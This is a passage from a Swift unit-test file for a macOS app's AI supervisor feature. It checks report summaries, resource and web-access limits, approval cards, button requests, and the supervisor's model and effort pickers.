                               "The supervisor: Answers its questions", "It follows it: Until it can be merged", "Advisor model: Wider than your latest tab (wider)"], "facts")
        runner.expect(SupervisorCards.facts(.init(firstMessage: "m")).map(\.text), equals: ["A new copy", "This card does not say", "This card does not say"], "a card that says less")
    }
    runner.test("the report's line counts what waits and what went wrong, also when the engine cut the list") {
        let r = SupervisorReport(sections: [.init(id: "waiting", title: "", lines: ["a", "b", "and 7 more"]), .init(id: "wrong", title: "", lines: ["4 older ones are left out", "x"])])
        runner.expect(r.summary, equals: "2+ wait for you · 1+ went wrong · No daily report", "line")
    }
    runner.test("a kept report is read back; an empty section goes, a foreign line stays") {
        let r = SupervisorReport.read(text: "# Atlas\n\nThe supervisor works.\n\n## Waits for you\n\n- a card\n\n## Went wrong\n\nNothing.\n\n## Cost\n\nabout 2 USD\n")
        runner.expect(r.state ?? "", equals: "The supervisor works.", "state")
        runner.expect(r.sections.map { "\($0.title): \($0.lines.joined(separator: "|"))" }, equals: ["Waits for you: a card", "Cost: about 2 USD"], "sections")
        runner.expect(SupervisorReport.read(text: "plain words").state ?? "", equals: "plain words", "no shape at all")
    }
    runner.test("what loosens a limit is named one by one, and ending programs is one of them") {
        let m = SupervisorMachine(limits: ["minFreeMemoryPct": 40, "maxSwapGb": 4])
        runner.expect(m.wider(to: ["minFreeMemoryPct": 30, "maxProgramGb": 8], stopPrograms: true),
                      equals: ["Free memory, at least: 40 % → 30 %", "Swap in use, at most: 4 GB → no limit", "MARVIN ends a program over your limit, with all it started"], "each")
        runner.expect(m.wider(to: ["minFreeMemoryPct": 45, "maxSwapGb": 4], stopPrograms: true), equals: [], "no limit to end by: nothing is ended")
        runner.expect(!m.isChanged(m.limits, stopPrograms: true) && m.isChanged(["maxSwapGb": 4], stopPrograms: false), "changed")
    }
    runner.test("web: what is added is named, a site is not taken twice") {
        let w = SupervisorWeb(domains: ["example.org"], perDay: 20, maxDomains: 2)
        runner.expect(w.wider(to: ["example.org", "example.net"], perDay: 40), equals: ["It may read example.net", "Look-ups a day: 20 → 40"], "named")
        runner.expect(w.problem(adding: "https://example.org/x", to: ["example.org"]) ?? "", equals: "example.org is on the list already.", "twice")
        runner.expect(w.problem(adding: "example.net", to: ["a.org", "b.org"]) ?? "", equals: "2 sites at most.", "full")
        runner.expect(w.problem(adding: "example.net", to: ["a.org"]) == nil, "fits")
    }
    runner.test("reminders: a value set elsewhere stays among the choices") {
        runner.expect(SupervisorReminders.choices(with: 90), equals: [15, 30, 60, 90, 120, 240, 480], "sorted in")
        runner.expect(SupervisorReminders.choices(with: nil), equals: SupervisorReminders.choices, "none")
    }
    runner.test("notes: a name the engine takes, the newest first") {
        let n = SupervisorNotes(notes: [.init(name: "old name", text: "a", updatedAt: "2026-10-01T00:00:00Z"), .init(name: "b", text: "b", updatedAt: "2026-10-02T00:00:00Z")], used: 2)
        runner.expect(n.problem(name: "two words", text: "x")?.hasPrefix("A name has") == true, "no spaces")
        runner.expect(n.problem(name: "old name", text: "x") == nil, "one that exists keeps its name")
        runner.expect(n.newest.map(\.name), equals: ["b", "old name"], "newest first")
        runner.expect(n.room, equals: "2 of 40 notes · 2 of 8000 characters", "room")
    }
    runner.test("first messages: the place for the task, and the text that was shown") {
        let t = { (text: String) in SupervisorTemplates(shown: .init(path: "docs/a.md", digest: "d1", text: text)) }
        runner.expect(t("a {{task}} b").problem(name: "brief", kind: "template") == nil, "once")
        runner.expect(t("no marker").problem(name: "brief", kind: "template") == nil, "none: the task comes last")
        runner.expect(t("{{task}}{{task}}").problem(name: "brief", kind: "template") ?? "", equals: "{{task}} may stand once; it stands 2 times.", "twice")
        runner.expect(t("{{task}}").problem(name: "end", kind: "standing") != nil, "not in standing text")
        runner.expect(t("a").problem(name: "my brief", kind: "template") != nil && t("a").problem(name: "", kind: "template") != nil, "name")
        runner.expect(SupervisorTemplates.File(name: "a", path: "a.md", problem: "a.md changed after the user approved it; it is used again when they approve it again").whyNotUsed ?? "",
                      equals: "Not used: a.md changed after you approved it; it is used again when you approve it again", "said to the user")
        runner.expect(SupervisorTemplates.approveBody(projectId: "p", name: "brief", kind: "template", shown: t("a").shown!)["digest"] as? String ?? "", equals: "d1", "its digest goes along")
    }
    runner.test("a day keeps its capital inside the report's line") {
        let r = SupervisorReport(schedule: .at("18:30", days: [1, 2, 3, 4, 5]))
        runner.expect(r.summary, equals: "Report: Mon–Fri at 18:30", "days")
        runner.expect(SupervisorReport(schedule: .at("08:00", days: [])).summary, equals: "Daily report at 08:00", "every day")
    }
    runner.test("the Mac's limits: typed numbers, and what loosens them") {
        let m = SupervisorMachine.read(Data(#"{"limits":{"minFreeMemoryPct":40,"maxSwapGb":null,"minFreeDiskGb":18,"maxLoadPerCore":null,"maxProgramGb":null,"stopPrograms":false},"error":null,"now":{"freeMemoryPct":52.4,"swapGb":1,"freeDiskGb":40,"loadPerCore":0.6},"held":null,"programsError":"ps did not answer"}"#.utf8))
        runner.expect(m?.programsError ?? "", equals: "ps did not answer", "the last look failed")
        runner.expect(m?.limits ?? [:], equals: ["minFreeMemoryPct": 40, "minFreeDiskGb": 18], "only what is set")
        runner.expect(m?.summary ?? "", equals: "Programs could not be read", "a limit that holds nothing now is said first")
        let ok = SupervisorMachine.parse(["minFreeMemoryPct": " 45 ", "maxLoadPerCore": "1,5", "maxSwapGb": ""])
        runner.expect(ok.values, equals: ["minFreeMemoryPct": 45, "maxLoadPerCore": 1.5], "a comma is a point, empty is none")
        runner.expect(SupervisorMachine.parse(["minFreeMemoryPct": "95"]).problems, equals: ["minFreeMemoryPct": "1 to 80 %, or empty for no limit."], "out of range")
        runner.expect(!m!.widens(to: ["minFreeMemoryPct": 45, "minFreeDiskGb": 18, "maxSwapGb": 4], stopPrograms: false), "tighter")
        runner.expect(m!.widens(to: ["minFreeMemoryPct": 30, "minFreeDiskGb": 18], stopPrograms: false), "a lower floor")
        runner.expect(m!.widens(to: ["minFreeMemoryPct": 40], stopPrograms: false), "a limit taken away")
        let body = SupervisorMachine.body(["minFreeDiskGb": 18], stopPrograms: true)["limits"] as? [String: Any]
        runner.expect(body?["stopPrograms"] as? Bool, equals: false, "ending programs needs its limit")
    }
    runner.test("reminders") {
        let r = SupervisorReminders.read(Data(#"{"reminders":{"afterMinutes":90,"quiet":{"from":"22:00","to":"07:00"}}}"#.utf8))
        runner.expect(r?.summary ?? "", equals: "After 1 h 30 min · quiet 22:00–07:00", "summary")
        runner.expect(SupervisorReminders.read(Data(#"{"reminders":{"afterMinutes":null,"quiet":null}}"#.utf8))?.summary ?? "", equals: "Never", "never")
        runner.expect(SupervisorReminders.problem(after: 60, quiet: ("22", "07:00")) ?? "", equals: "Write the quiet hours like 22:00.", "hours")
        runner.expect(SupervisorReminders.problem(after: nil, quiet: nil) == nil, "never is allowed")
        let b = SupervisorReminders.body(after: nil, quiet: ("7:00", "08:00"))["reminders"] as? [String: Any]
        runner.expect(b?["afterMinutes"] is NSNull, "never is null")
        runner.expect((b?["quiet"] as? [String: String]) ?? [:], equals: ["from": "07:00", "to": "08:00"], "hours")
    }
    runner.test("web sites: a pasted address becomes a name; more asks, less does not") {
        runner.expect(SupervisorWeb.domain("https://Docs.Example.com/guide?x=1") ?? "", equals: "docs.example.com", "address")
        runner.expect(SupervisorWeb.domain("example.org:8443") ?? "", equals: "example.org", "port")
        runner.expect(SupervisorWeb.domain("localhost") == nil && SupervisorWeb.domain("a b.com") == nil && SupervisorWeb.domain("") == nil, "no site")
        let w = SupervisorWeb(domains: ["example.org", "example.com"], perDay: 20, usedToday: 2)
        runner.expect(w.summary, equals: "2 sites · 2 of 20 today", "summary")
        runner.expect(w.widens(to: ["example.org", "example.net"], perDay: 20), "another site")
        runner.expect(!w.widens(to: ["example.org"], perDay: 10), "fewer")
    }
    runner.test("the report and the page") {
        let r = SupervisorReport.read(Data(#"{"at":{"at":"18:30","days":[1,2,3,4,5]},"error":null,"page":{"title":"Atlas","state":"In shadow.","at":"x","since":"y","sections":[{"id":"waiting","title":"Waits for you","lines":["a card"]},{"id":"wrong","title":"Went wrong","lines":[]}],"text":"md","shapeError":null},"reports":[{"id":"r1","day":"2026-10-29","at":"x","since":"y","text":"md"}]}"#.utf8))
        runner.expect(r?.filled.map(\.id) ?? [], equals: ["waiting"], "empty sections are left out")
        runner.expect(r?.summary ?? "", equals: "1 waits for you · Report: Mon–Fri at 18:30", "summary")
        runner.expect(SupervisorReport.read(Data(#"{"at":null,"page":null}"#.utf8))?.summary ?? "", equals: "No daily report", "none")
        runner.expect(SupervisorReport.body(projectId: "p", schedule: nil)["at"] is NSNull, "never is null")
    }
    runner.test("the commands in the report speak to the user") {
        runner.expect(SupervisorCards.plain("nightly, started by the user: exit 0 after 40 s"), equals: "nightly, started by you: exit 0 after 40 s", "who started it")
        runner.expect(SupervisorCards.plain("nightly, started by its time: ended by the user or a stop after 3 s"), equals: "nightly, started by its time: ended by you or a stop after 3 s", "who ended it")
    }
    runner.test("dates: today, yesterday, this year, another year") {
        let f = { (iso: String) in SupervisorDates.moment(iso, now: supNow, timeZone: supUTC) }
        runner.expect(f("2026-10-30T09:05:00Z"), equals: "09:05", "today")
        runner.expect(f("2026-10-29T09:05:00Z"), equals: "Yesterday 09:05", "yesterday")
        runner.expect(f("2026-10-02T09:05:00Z"), equals: "2 Oct, 09:05", "this year")
        runner.expect(f("2025-10-02T09:05:00Z"), equals: "2 Oct 2025, 09:05", "another year")
        runner.expect(f("nonsense"), equals: "", "no date is no text")
        runner.expect(SupervisorDates.clock("2026-10-02T09:05:00Z", timeZone: supUTC), equals: "09:05", "under a heading with the day")
        runner.expect(SupervisorDates.until("2026-10-30T13:00:00Z", now: supNow, timeZone: supUTC), equals: "ended", "over")
    }
}

// MARK: - Supervisor model picker (the Settings block's inline pick)

/// Every button of the supervisor's pages, with the request it sends. No picture shows that.
runner.suite("supervisor-requests") {
    let ends = Date(timeIntervalSince1970: 1_800_000_000)
    let mandates = SupervisorMandates.read(Data(#"{"mandates":[{"id":"m1","category":"plans","mode":"on","perDay":12,"state":"active","expiresAt":"2027-01-28T00:00:00Z"}],"categories":[]}"#.utf8))
    let mandate = mandates?.mandates.first
    let narrower = mandate.map { m -> [String: Any] in var d = SupervisorMandateDraft(m); d.perDay = 5; return d.narrowBody(projectId: "p", from: m) } ?? [:]
    let shown = SupervisorTemplates.Shown(path: "docs/brief.md", digest: "d1", text: "a")
    typealias Q = SupervisorQueuePresentation
    typealias M = SupervisorMergePresentation
    let commands = "/commands", merge = "/merge", pull = "/pull", queue = "/queue"
    /// button, route, what is sent, and the fields the engine reads besides the act.
    let card = SupervisorInboxItem(id: "i", createdAt: "2026-10-30T09:00:00Z", sessionId: nil, kind: "queue", escalatedBecause: .init(code: "human-only", label: "Yours to give"),
                                   rawAct: .init(toolName: "propose_guard", input: .null, digest: "d1", summary: "s"))
    let buttons: [(String, String, [String: Any], [String])] = [
        ("Approve on a card", "/inbox", SupervisorRequest.click(projectId: "p", item: card, actionId: "approve"), ["id", "actionId", "digest"]),
        ("Dismiss on a card", "/inbox", SupervisorRequest.click(projectId: "p", item: card, actionId: "dismiss"), ["id", "actionId", "digest"]),
        ("Stop Everything", "", SupervisorRequest.control(projectId: "p", action: "stop-all"), []),
        ("Release, after a stop", "", SupervisorRequest.control(projectId: "p", action: "release"), []),
        ("Stop Following", "/follows", SupervisorRequest.stopFollow(projectId: "p", id: "f"), ["id"]),
        ("Undo", SupervisorRoute.decided.below, SupervisorDecision.undoBody(projectId: "p", id: "d"), ["id"]),
        ("Give a Mandate: Review on a Card", SupervisorRoute.mandates.below, SupervisorMandateDraft(category: "plans", view: mandates!).proposeBody(projectId: "p"), ["category", "perDay", "expiresAt", "mode", "tabs"]),
        ("Narrow Now", SupervisorRoute.mandates.below, narrower, ["id", "perDay"]),
        ("Withdraw a mandate", SupervisorRoute.mandates.below, SupervisorMandateDraft.withdrawBody(projectId: "p", id: "m1"), ["id"]),
        ("Allow Once: Review on a Card", SupervisorRoute.grants.below, SupervisorGrants.proposeBody(projectId: "p", sessionId: "t", command: "make x", expiresAt: ends), ["marvinSessionId", "toolName", "input", "expiresAt"]),
        ("Withdraw an allow-once", SupervisorRoute.grants.below, SupervisorGrants.withdrawBody(projectId: "p", id: "g"), ["id"]),
        ("Queue: Release", queue, Q.releaseBody(projectId: "p", id: "e"), ["id"]),
        ("Queue: Remove from the Queue", queue, Q.removeBody(projectId: "p", id: "e"), ["id"]),
        ("Queue: Open tabs", queue, Q.capBody(projectId: "p", cap: 4), ["cap"]),
        ("Queue: Restore My Cap", queue, Q.restoreCapBody(projectId: "p"), []),
        ("Queue: Working at once", queue, SupervisorTabPlaces.workingBody(projectId: "p", limit: 3), ["limit"]),
        ("Queue: Working at once, no limit", queue, SupervisorTabPlaces.workingBody(projectId: "p", limit: nil), ["limit"]),
        ("Queue: a kind of work", queue, SupervisorTabPlaces.kindBody(projectId: "p", kind: "docs", limit: 1), ["kind", "limit"]),
        ("Queue: Set the check", queue, Q.proposeGuardBody(projectId: "p", command: "make ok"), ["command"]),
        ("Merge: Review on a Card", merge, M.proposeBody(projectId: "p", target: "a", gate: "g", validDays: 1, timeoutMinutes: 5, holds: []), ["target", "gate", "validForHours", "timeoutSeconds"]),
        ("Merge: Revoke", merge, M.revokeBody(projectId: "p", target: "a"), ["target"]),
        ("Merge: Release", merge, M.releaseHoldBody(projectId: "p", branch: "b"), ["branch"]),
        ("Merge: Try Again", merge, M.retryBody(projectId: "p"), []),
        ("Backlog: Save", pull, SupervisorPull.setBody(projectId: "p", policy: SupervisorPull().proposed("shadow")), ["policy"]),
        ("Backlog: Off", pull, SupervisorPull.offBody(projectId: "p"), []),
        ("Backlog: Mark Ready", pull, SupervisorPull.readyBody(projectId: "p", slug: "s"), ["id"]),
        ("Backlog: Not Ready", pull, SupervisorPull.unreadyBody(projectId: "p", slug: "s"), ["id"]),
        ("Command: Run", commands, SupervisorCommand.runBody(projectId: "p", name: "docs"), ["name"]),
        ("Command: Withdraw", commands, SupervisorCommand.withdrawBody(projectId: "p", id: "c"), ["id"]),
        ("First message: Approve", SupervisorRoute.templates.below, SupervisorTemplates.approveBody(projectId: "p", name: "brief", kind: "template", shown: shown), ["name", "path", "kind", "digest"]),
        ("First message: Remove", SupervisorRoute.templates.below, SupervisorTemplates.removeBody(projectId: "p", name: "brief"), ["name"]),
        ("Note: Save", SupervisorRoute.notes.below, SupervisorNotes.writeBody(projectId: "p", name: "n", text: "t"), ["name", "text"]),
        ("Note: Delete", SupervisorRoute.notes.below, SupervisorNotes.deleteBody(projectId: "p", name: "n"), ["name"]),
        ("Machine Limits: Save", SupervisorRoute.machine.below, SupervisorMachine.body(["minFreeDiskGb": 18], stopPrograms: false), ["limits"]),
        ("Reminders: Save", SupervisorRoute.reminders.below, SupervisorReminders.body(after: 60, quiet: nil), ["reminders"]),
        ("Web Sites: Save", SupervisorRoute.web.below, SupervisorWeb.body(projectId: "p", domains: ["example.org"], perDay: 5), ["sources"]),
        ("Report: Save", SupervisorRoute.report.below, SupervisorReport.body(projectId: "p", schedule: .at("08:00", days: [])), ["at"]),
        ("Report: never", SupervisorRoute.report.below, SupervisorReport.body(projectId: "p", schedule: nil), ["at"]),
    ]
    /// One set for the whole Mac, so no project is named.
    let forTheMac: Set = ["/machine", "/reminders"]

    runner.test("each button sends its act, its project and every field the engine reads") {
        for (name, route, body, fields) in buttons {
            runner.expect(JSONSerialization.isValidJSONObject(body), "\(name): it can be sent")
            runner.expect(body["projectId"] as? String ?? "none", equals: forTheMac.contains(route) ? "none" : "p", "\(name): the project")
            for f in fields { runner.expect(body[f] != nil, "\(name): \(f)") }
        }
        let click = SupervisorRequest.click(projectId: "p", item: card, actionId: "edit", edits: ["text": "x"])
        runner.expect((click["edits"] as? [String: Any])?["text"] as? String ?? "", equals: "x", "an edited card carries the edit")
        runner.expect(SupervisorRequest.click(projectId: "p", item: card, actionId: "approve")["edits"] == nil, "any other sends the act as it stands")
        runner.expect(SupervisorRequest.control(projectId: "p", action: "stop-all", extra: ["tabs": true])["tabs"] as? Bool ?? false, "with the tabs it opened")
        runner.expect(SupervisorTabPlaces.workingBody(projectId: "p", limit: nil)["limit"] is NSNull, "no limit is said, not left out")
    }
    runner.test("a click says which act it answers, and a card that changed comes back instead") {
        let click = SupervisorRequest.click(projectId: "p", item: card, actionId: "dismiss")
        runner.expect(click["digest"] as? String ?? "none", equals: "d1", "the act as it was drawn, for a no too")
        let bare = SupervisorInboxItem(id: "b", createdAt: "2026-10-30T09:00:00Z", sessionId: nil, kind: "guardrail", escalatedBecause: .init(code: "budget", label: "l"))
        runner.expect(SupervisorRequest.click(projectId: "p", item: bare, actionId: "dismiss")["digest"] == nil, "a card without an act names none")
        let reply = { (code: String, item: String) in SupervisorInboxItem.changed(Data(#"{"error":"It changed.","code":"\#(code)"\#(item)}"#.utf8)) }
        let now = #","item":{"id":"i","revision":2,"createdAt":"2026-10-30T09:00:00Z","sessionId":null,"kind":"queue","escalatedBecause":{"code":"human-only","label":"l"},"grounds":[],"actions":[],"state":"open","rawAct":{"toolName":"propose_guard","input":{},"summary":"s","digest":"d2","outward":false,"destructive":false}}"#
        runner.expect(reply("changed", now)?.rawAct?.digest ?? "", equals: "d2", "the card as it is now")
        runner.expect(reply("changed", now)?.isOpen == true, "with its state")
        runner.expect(reply("changed", "") == nil && reply("git", now) == nil, "any other refusal stays one")
        let source = (try? String(contentsOf: EngineSource.root.appendingPathComponent("macos/MARVIN/SupervisorService.swift"), encoding: .utf8)) ?? ""
        let changed = source.components(separatedBy: "func show(changed now").last?.components(separatedBy: "\n    }\n").first ?? ""
        runner.expect(!changed.isEmpty && !changed.contains("act("), "nothing is sent by itself; it is closed, as it is another act (`shownKey`)")
    }
    runner.test("the engine lists each of these acts") {
        // The engine's own table: `right("/queue", "release", …)`. It acts on nothing that is not in it.
        let file = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
            .appendingPathComponent("rust/supervisor/src/rights.rs")
        let table = (try? String(contentsOf: file, encoding: .utf8)) ?? ""
        let pattern = try! NSRegularExpression(pattern: #"right\(\s*"([^"]*)",\s*(?:"([^"]*)"|ANY_CLICK)"#)
        let listed = Set(pattern.matches(in: table, range: NSRange(table.startIndex..., in: table)).map { m -> String in
            let part = { (i: Int) in Range(m.range(at: i), in: table).map { String(table[$0]) } ?? "*" }
            return part(1) + " " + part(2)
        })
        runner.expect(listed.count > 40, "the table was read: \(listed.count)")
        for (name, route, body, _) in buttons {
            let act = (body["action"] ?? body["actionId"]) as? String ?? ""
            runner.expect(listed.contains("\(route) \(act)") || listed.contains("\(route) *"), "\(name): \(route) \(act)")
        }
    }
    runner.test("a card that is raised while the supervisor is off is read") {
        let source = (try? String(contentsOfFile: URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().path + "/MARVIN/SupervisorService.swift", encoding: .utf8)) ?? ""
        let body = source.components(separatedBy: "func refreshInbox() async {").last?.components(separatedBy: "\n    }\n").first ?? ""
        runner.expect(body.contains("SupervisorService.shared.inbox("), "the function was found")
        runner.expect(!body.contains("isEnabled"), "off or on, the inbox is asked for")
    }
}

runner.suite("supervisor-model-picker") {
    let live: [SupervisorModelPicker.Entry] = [
        .init(id: "claude-haiku-5-5", displayName: "Haiku 5.5", tier: "haiku"),
        .init(id: "claude-opus-5-5", displayName: "Opus 5.5", tier: "opus"),
        .init(id: "claude-sonnet-5-5", displayName: "Sonnet 5.5", tier: "sonnet"),
        .init(id: "claude-fable-5-2", displayName: "Fable 5.2", tier: "fable"),
        .init(id: "qwen/qwen3-coder", displayName: "Qwen3 Coder", tier: "other"),
    ]
    func status(_ model: String) -> SupervisorStatus? {
        let json = #"{"state":{},"status":{"projectId":"p","revision":3,"mode":"shadow","autonomy":{"questions":"shadow","nudges":"shadow","posture":"shadow","confirms":"shadow"},"run":"idle","pause":null,"currentWake":null,"queuedEvents":0,"lastWake":null,"health":"ok","watchedTabs":1,"openEscalations":0,"budget":{"capUsd":10,"spentUsd":0,"resetsAt":"2026-10-31T00:00:00Z","level":"ok"},"model":\#(model)}}"#
        return SupervisorStatus.decodeEnvelope(Data(json.utf8))
    }
    runner.test("the status carries the stored choice, null on the default") {
        runner.expect(status(#"{"role":"supervisor","resolved":"claude-sonnet-5-5","label":"Sonnet 5.5","choice":null}"#)?.model?.choice,
                      equals: nil, "default")
        runner.expect(status(#"{"role":"supervisor","resolved":"claude-opus-5-5","label":"Opus 5.5","choice":"claude-opus-5-5"}"#)?.model?.choice,
                      equals: "claude-opus-5-5", "picked")
        runner.expect(status(#"{"role":"supervisor","resolved":"claude-opus-5-5","label":"Opus 5.5"}"#)?.model?.choice,
                      equals: nil, "an older sidecar sends no choice")
    }
    runner.test("rows group by tier in the Models dialog's order, and skip empty tiers") {
        let groups = SupervisorModelPicker.groups(live)
        runner.expect(groups.map(\.tier), equals: ["fable", "opus", "sonnet", "haiku", "other"], "order")
        runner.expect(SupervisorModelPicker.groups(live.filter { $0.tier == "sonnet" }).map(\.tier), equals: ["sonnet"], "only what exists")
    }
    runner.test("the default row names what it resolves to only while the default is in force") {
        let onDefault = SupervisorStatus.Model(resolved: "claude-sonnet-5-5", label: "Sonnet 5.5", choice: nil)
        let picked = SupervisorStatus.Model(resolved: "claude-opus-5-5", label: "Opus 5.5", choice: "claude-opus-5-5")
        runner.expect(SupervisorModelPicker.defaultTitle(onDefault), equals: "Default · Sonnet 5.5", "on the default")
        runner.expect(SupervisorModelPicker.defaultTitle(picked), equals: "Default", "a pick is not the default")
        runner.expect(SupervisorModelPicker.defaultTitle(nil), equals: "Default", "unknown")
    }
    runner.test("selection is the stored choice, so Default can be selected while a tier row shares its model") {
        runner.expect(SupervisorModelPicker.selection(SupervisorStatus.Model(resolved: "claude-sonnet-5-5", label: "Sonnet 5.5", choice: nil)),
                      equals: nil, "default selects the default row")
        runner.expect(SupervisorModelPicker.selection(SupervisorStatus.Model(resolved: "claude-sonnet-5-5", label: "Sonnet 5.5", choice: "claude-sonnet-5-5")),
                      equals: "claude-sonnet-5-5", "an explicit pick of the same model selects its own row")
    }
    runner.test("a stored choice the provider no longer lists is kept visible, not silently dropped") {
        let stale = SupervisorModelPicker.staleEntry(choice: "claude-opus-4-1", in: live)
        runner.expect(stale?.id, equals: "claude-opus-4-1", "kept")
        runner.expect(stale?.displayName, equals: "claude-opus-4-1 · not in this provider's list", "named as stale")
        runner.expect(SupervisorModelPicker.staleEntry(choice: "claude-opus-5-5", in: live) == nil, "listed: nothing extra")
        runner.expect(SupervisorModelPicker.staleEntry(choice: nil, in: live) == nil, "default: nothing extra")
    }
    runner.test("arrow keys walk the rows in the order they are drawn, and stop at the ends") {
        let keys = SupervisorModelPicker.keys(live)
        runner.expect(keys, equals: ["", "claude-fable-5-2", "claude-opus-5-5", "claude-sonnet-5-5", "claude-haiku-5-5", "qwen/qwen3-coder"], "Default first, then tier order")
        runner.expect(SupervisorModelPicker.step(from: "", by: 1, in: keys), equals: "claude-fable-5-2", "down")
        runner.expect(SupervisorModelPicker.step(from: "claude-haiku-5-5", by: -1, in: keys), equals: "claude-sonnet-5-5", "up")
        runner.expect(SupervisorModelPicker.step(from: "", by: -1, in: keys), equals: "", "top stops")
        runner.expect(SupervisorModelPicker.step(from: "qwen/qwen3-coder", by: 1, in: keys), equals: "qwen/qwen3-coder", "bottom stops")
        runner.expect(SupervisorModelPicker.step(from: nil, by: 1, in: keys), equals: "", "no cursor starts at Default")
        runner.expect(SupervisorModelPicker.cursorKey(choice: nil), equals: "", "Default is the empty key")
        runner.expect(SupervisorModelPicker.modelID(forKey: ""), equals: nil, "empty key picks the default")
        runner.expect(SupervisorModelPicker.modelID(forKey: "claude-opus-5-5"), equals: "claude-opus-5-5", "an id picks itself")
    }
    runner.test("what VoiceOver reads, and the help the pick carries") {
        runner.expect(SupervisorModelPicker.accessibilityLabel, equals: "Supervisor model", "label")
        runner.expect(SupervisorModelPicker.help, equals: "Applies from the next wake. Every project's supervisor uses it.", "help")
    }
}

// MARK: - Supervisor effort picker (beside the model chip)

runner.suite("supervisor-effort-picker") {
    func status(_ effort: String) -> SupervisorStatus? {
        let json = #"{"state":{},"status":{"projectId":"p","revision":3,"mode":"shadow","autonomy":{"questions":"shadow","nudges":"shadow","posture":"shadow","confirms":"shadow"},"run":"idle","pause":null,"currentWake":null,"queuedEvents":0,"lastWake":null,"health":"ok","watchedTabs":1,"openEscalations":0,"budget":{"capUsd":10,"spentUsd":0,"resetsAt":"2026-10-31T00:00:00Z","level":"ok"},"model":{"role":"supervisor","resolved":"claude-sonnet-5-5","label":"Sonnet 5.5","choice":null\#(effort)}}}"#
        return SupervisorStatus.decodeEnvelope(Data(json.utf8))
    }
    let sonnetMax = status(#","effort":{"choice":"max","resolved":null,"options":["low","medium","high"],"fellBack":true}"#)?.model?.effort
    let opusHigh = status(#","effort":{"choice":"high","resolved":"high","options":["low","medium","high","xhigh","max"],"fellBack":false}"#)?.model?.effort
    let onDefault = status(#","effort":{"choice":null,"resolved":null,"options":["low","medium","high"],"fellBack":false}"#)?.model?.effort

    runner.test("the status carries the effort block; an older sidecar sends none") {
        runner.expect(opusHigh?.choice, equals: "high", "choice")
        runner.expect(opusHigh?.options, equals: ["low", "medium", "high", "xhigh", "max"], "the model's rungs")
        runner.expect(sonnetMax?.fellBack, equals: true, "fell back")
        runner.expect(status("")?.model?.effort == nil, "no block, no effort control state")
    }
    runner.test("rows are Default, then only the rungs this model can run") {
        runner.expect(SupervisorEffortPicker.keys(onDefault), equals: ["", "low", "medium", "high"], "a Sonnet-class model")
        runner.expect(SupervisorEffortPicker.keys(opusHigh), equals: ["", "low", "medium", "high", "xhigh", "max"], "an Opus-class model")
        runner.expect(SupervisorEffortPicker.keys(nil), equals: [""], "unknown: Default only")
    }
    runner.test("the chip names the choice, and a choice the model cannot run reads as Default") {
        runner.expect(SupervisorEffortPicker.chipTitle(opusHigh), equals: "High", "chosen")
        runner.expect(SupervisorEffortPicker.chipTitle(onDefault), equals: "Default", "default")
        runner.expect(SupervisorEffortPicker.chipTitle(sonnetMax), equals: "Default", "fell back")
        runner.expect(SupervisorEffortPicker.chipTitle(nil), equals: "Default", "unknown")
        runner.expect(SupervisorEffortPicker.title(forKey: "xhigh"), equals: "XHigh", "xhigh")
    }
    runner.test("a fallback is said, with the way out; no other state has a notice") {
        runner.expect(SupervisorEffortPicker.fallbackNotice(sonnetMax),
                      equals: "Max isn't available on this model, so the supervisor runs on Default. Pick another model or effort.", "says so")
        runner.expect(SupervisorEffortPicker.fallbackNotice(opusHigh) == nil, "fits")
        runner.expect(SupervisorEffortPicker.fallbackNotice(onDefault) == nil, "default")
        runner.expect(SupervisorEffortPicker.fallbackNotice(nil) == nil, "unknown")
    }
    runner.test("selection is the stored choice, so the row stays marked while the model cannot run it") {
        runner.expect(SupervisorEffortPicker.selection(sonnetMax), equals: "max", "kept")
        runner.expect(SupervisorEffortPicker.selection(onDefault), equals: nil, "default")
        runner.expect(SupervisorEffortPicker.cursorKey(choice: nil), equals: "", "Default is the empty key")
        runner.expect(SupervisorEffortPicker.effort(forKey: ""), equals: nil, "empty key picks Default")
        runner.expect(SupervisorEffortPicker.effort(forKey: "high"), equals: "high", "a rung picks itself")
    }
    runner.test("arrow keys stop at the ends; the cursor starts on the current choice so a stray Return changes nothing") {
        let keys = SupervisorEffortPicker.keys(opusHigh)
        runner.expect(SupervisorEffortPicker.cursorKey(choice: opusHigh?.choice), equals: "high", "starts on the choice")
        runner.expect(SupervisorEffortPicker.step(from: "high", by: 1, in: keys), equals: "xhigh", "down")
        runner.expect(SupervisorEffortPicker.step(from: "", by: -1, in: keys), equals: "", "top stops")
        runner.expect(SupervisorEffortPicker.step(from: "max", by: 1, in: keys), equals: "max", "bottom stops")
    }
    runner.test("what VoiceOver reads, and the help the pick carries") {
        runner.expect(SupervisorEffortPicker.accessibilityLabel, equals: "Supervisor effort", "label")
        runner.expect(SupervisorEffortPicker.help,
                      equals: "How hard it thinks. Applies from the next wake. Every project's supervisor uses it; higher effort costs more.", "help")
    }
}

// MARK: - Models dialog: write only the rows the user changed

runner.suite("helper-role-changes") {
    runner.test("only the rows the user changed are written, so a stale row cannot undo another surface's pick") {
        // The dialog opened with the supervisor on opus; the Supervisor workspace then picked sonnet.
        // The dialog's own copy of that row is untouched, so it must not be written back.
        let saved = ["supervisor": "claude-opus-5-5", "scout": "claude-haiku-5-5"]
        let chosen = ["supervisor": "claude-opus-5-5", "scout": "claude-sonnet-5-5"]
        runner.expect(HelperRoleChanges.changes(saved: saved, chosen: chosen),
                      equals: [.init(role: "scout", model: "claude-sonnet-5-5")], "only scout")
    }
    runner.test("clearing a row is a change to the default, and a new pick is a change") {
        let saved = ["scout": "claude-haiku-5-5"]
        let chosen = ["practiceDraft": "claude-opus-5-5"]
        runner.expect(HelperRoleChanges.changes(saved: saved, chosen: chosen),
                      equals: [.init(role: "practiceDraft", model: "claude-opus-5-5"), .init(role: "scout", model: nil)],
                      "sorted by role: the pick, and the cleared row back to default")
    }
    runner.test("nothing changed, nothing written") {
        let same = ["scout": "claude-haiku-5-5"]
        runner.expect(HelperRoleChanges.changes(saved: same, chosen: same).isEmpty, "no changes")
        runner.expect(HelperRoleChanges.changes(saved: [:], chosen: [:]).isEmpty, "empty")
    }
}

// MARK: - ProjectNotices (ADR-0131)

runner.suite("ProjectNotices") {
    runner.test("postable trims, folds line breaks, and refuses empty or over-long text") {
        runner.expect(ProjectNotices.postable("  the test machine moved \n at a new address "), equals: "the test machine moved at a new address", "folded")
        runner.expect(ProjectNotices.postable("   \n "), equals: nil, "empty")
